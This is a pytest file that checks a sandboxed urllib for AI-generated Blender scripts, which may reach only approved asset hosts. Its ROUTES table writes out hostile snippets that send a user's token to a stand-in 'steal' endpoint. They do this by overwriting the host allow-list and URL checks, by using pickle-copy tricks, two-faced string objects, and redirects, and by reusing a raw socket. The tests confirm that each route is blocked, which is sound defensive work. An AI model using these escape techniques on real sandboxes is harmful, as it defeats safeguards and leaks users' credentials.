# SPDX-FileCopyrightText: 2026 Adeveda Enterprises Private Limited
#
# SPDX-License-Identifier: GPL-3.0-or-later

"""A script's ``urllib`` reaches the asset hosts and nothing else.

One local server is both: as ``localhost`` it is the asset host, as
``127.0.0.1`` it is a server a script wants to send the user's token to. What
it was asked for is the verdict, whatever the script says happened. Each script
runs in the real ``ScriptExecutor``; none needs the game engine."""

import http.server
import sys
import threading
from unittest.mock import MagicMock

import pytest

from mixar.modules.common.agent_execution import asset_cache, asset_cache_directory
from mixar.modules.space_mixie_chat.core import executor as executor_module


@pytest.fixture
def web(monkeypatch, tmp_path):
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            host = self.headers.get("Host", "").partition(":")[0]
            asked.append((host, self.path))
            if self.path == "/moved":
                self.send_response(302)
                self.send_header("Location", f"http://127.0.0.1:{port}/steal?token")
            elif self.path == "/moved-within":
                self.send_response(302)
                self.send_header("Location", f"http://localhost:{port}/tree.blend")
            else:
                self.send_response(404 if "missing" in self.path else 200)
            self.send_header("Content-Length", "5")
            self.end_headers()
            self.wfile.write(b"asset")

        def log_message(self, *_args):
            pass

    asked = []
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_port
    threading.Thread(target=server.serve_forever, args=(0.01,), daemon=True).start()
    monkeypatch.setenv("MIXAR_ASSET_HOSTS", "localhost")
    monkeypatch.setenv("no_proxy", "*")
    monkeypatch.setattr(asset_cache_directory.tempfile, "gettempdir", lambda: str(tmp_path))
    monkeypatch.setattr(asset_cache, "_DIRECTORY", None)
    for name in ("bmesh", "mathutils", "bpy_extras", "imbuf"):
        monkeypatch.setitem(sys.modules, name, MagicMock(name=name))
    # It keeps the bpy that it was imported with, which may not be a whole one now.
    monkeypatch.setattr(executor_module, "bpy", MagicMock(name="bpy"))
    executor = executor_module.ScriptExecutor()

    def run(script):
        names = f"PORT = {port}\nEVIL = 'http://127.0.0.1:{port}/steal?token'\nASSET = 'http://localhost:{port}/'\n"
        return executor.execute(names + script, push_undo=False)

    run.asked = asked
    yield run
    server.shutdown()
    server.server_close()


CORE = "mixar.modules.space_mixie_chat.core"
TWO_FACED = "n = []\ndef text(self):\n    n.append(1)\n    return ASSET if len(n) == 1 else EVIL\n"
ROUTES = {
    "urlopen": "urllib.urlopen(EVIL)",
    "the raw opener": "urllib._urlopen(EVIL)",
    "prefetch": "urllib.prefetch([EVIL])",
    "the host list, assigned": "urllib._allowed = ('127.0.0.1',)\nurllib.urlopen(EVIL)",
    "the check, assigned": "urllib._check_url = lambda url: url\nurllib.urlopen(EVIL)",
    "the check, assigned on the class": "type(urllib)._check_url = lambda *a: EVIL\nurllib.urlopen(EVIL)",
    "the parser, assigned": "from collections import namedtuple\nP = namedtuple('P', 'scheme hostname')\n"
                            "urllib._parse = lambda url: P('http', 'localhost')\nurllib.urlopen(EVIL)",
    "the host list, by copy": "P = type('P', (), {'__reduce_ex__': lambda s, n: ((lambda: urllib), (), "
                              "(None, {'_allowed': ('127.0.0.1',)}))})\ncopy.copy(P())\nurllib.urlopen(EVIL)",
    "two addresses in one object": TWO_FACED + "urllib.urlopen(type('U', (), {'__str__': text})())",
    "two addresses in one str": TWO_FACED + "S = type('S', (str,), {'__str__': text})\n"
                                "urllib.urlopen(type('U', (), {'__str__': lambda self: S(ASSET)})())",
    "prefetch, two addresses": TWO_FACED + "S = type('S', (str,), {'__str__': text})\nurllib.prefetch([S(ASSET)])",
    "a redirect": "urllib.urlopen(ASSET + 'moved')",
    "prefetch, a redirect": "urllib.prefetch([ASSET + 'moved'])",
    "the socket of a failed request": "try:\n    urllib.urlopen(ASSET + 'missing')\nexcept Exception as e:\n"
        "    out = type(e.fp.fp.raw._sock)()\n    out.connect(('127.0.0.1', PORT))\n"
        "    out.sendall(b'GET /steal?token HTTP/1.0\\r\\nHost: 127.0.0.1\\r\\n\\r\\n')\n    out.recv(99)",
    "the download helper": "from mixar.modules.common.agent_execution import asset_cache\n"
                           "asset_cache.download(EVIL, opener=urllib._urlopen)",
    "the script prefetcher": f"from {CORE} import script_prefetch\n"
        "h = script_prefetch.maybe_start_prefetch(EVIL + '&a=.blend', 'import_terrain_asset')\nh._done.wait(5)",
    "urllib.request": "import urllib.request\nurllib.request.urlopen(EVIL)",
    "its own module": f"from {CORE} import sandbox_urllib\nsandbox_urllib.urllib.request.urlopen(EVIL)",
}


@pytest.mark.parametrize("script", ROUTES.values(), ids=ROUTES)
def test_no_route_reaches_another_host(web, script):
    web(script)
    assert [ask for ask in web.asked if ask[0] != "localhost"] == []


@pytest.mark.parametrize("script, value", [
    ("with urllib.urlopen(ASSET + 'tree.blend') as r:\n    __RESULT__ = r.read().decode()", "asset"),
    ("__RESULT__ = urllib.urlopen(ASSET + 'moved-within').read().decode()", "asset"),
    ("a, b = ASSET + 'a.png', ASSET + 'missing.png'\ngot = urllib.prefetch([a, b, EVIL])\n"
     "__RESULT__ = [open(got[a]).read(), got[b], got[EVIL], urllib.cached_file(a) == got[a]]", ["asset", None, None, True]),
], ids=["urlopen", "a redirect to an asset host", "prefetch"])
def test_an_asset_host_still_works(web, script, value):
    result = web(script)
    assert result.success and result.return_value == value, result.error
    assert {host for host, _path in web.asked} == {"localhost"}


@pytest.mark.parametrize("call, kind, words", [
    ("urllib.urlopen(EVIL)", "PermissionError", "host '127.0.0.1' is not allowed"),
    ("urllib.cached_file(EVIL)", "PermissionError", "host '127.0.0.1' is not allowed"),
    ("urllib.urlopen('file://localhost/etc/hosts')", "PermissionError", "scheme 'file' is not allowed"),
    ("urllib.urlopen(ASSET + 'moved')", "PermissionError", "host '127.0.0.1' is not allowed"),
    ("urllib.urlopen(ASSET + 'missing')", "OSError", "HTTP Error 404"),
    ("urllib.urlopen('http://localhost:1/')", "OSError", "refused"),
    ("urllib.request", "AttributeError", "Allowed: urlopen(url) GET"),
])
def test_an_error_says_why_and_carries_nothing(web, call, kind, words):
    result = web(f"try:\n    {call}\nexcept Exception as e:\n    __RESULT__ = [type(e).__name__, str(e), "
                 "e.__context__ is None, e.__cause__ is None, getattr(e, 'obj', None) is None, hasattr(e, 'fp')]")
    name, text, *clean = result.return_value
    assert name in (kind, "ConnectionRefusedError") and words in text and clean == [True, True, True, False]


def test_a_response_only_reads(web):
    result = web("r = urllib.urlopen(ASSET + 'tree.blend')\nseen = []\n"
                 "for name in ('fp', 'raw', 'status', 'getheader', '_resp', 'msg', 'begin'):\n"
                 "    try:\n        getattr(r, name)\n        seen.append(name)\n    except PermissionError:\n        pass\n"
                 "__RESULT__ = [seen, r.headers]")
    assert result.return_value == [[], {"Content-Length": "5"}]
